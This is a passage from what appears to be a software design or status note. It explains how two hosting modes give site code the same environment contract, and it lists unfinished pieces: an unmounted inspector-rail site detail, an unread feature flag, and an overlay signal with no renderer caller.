the isolate — the facet host already builds the env it hands `SiteData`, and a
stateless active site gets a Rally entry module in front of its own that does
the same. Both modes therefore present one contract, which is the point: a
model writes the same asset fallback either way.

**Not yet built:** the rail's site detail exists and is tested but is not yet
*mounted* — `inspector-rail.tsx` still renders the ordinary resource card for a
site, and the flag that will gate it is wired end to end but reads nowhere. The
overlay signal the main process accepts has no renderer caller yet either, so a
dialog opened over a live preview would still be painted over. Nothing that
protects data is scoped by the flag: an artifact's authorization is structural
and holds with it off.
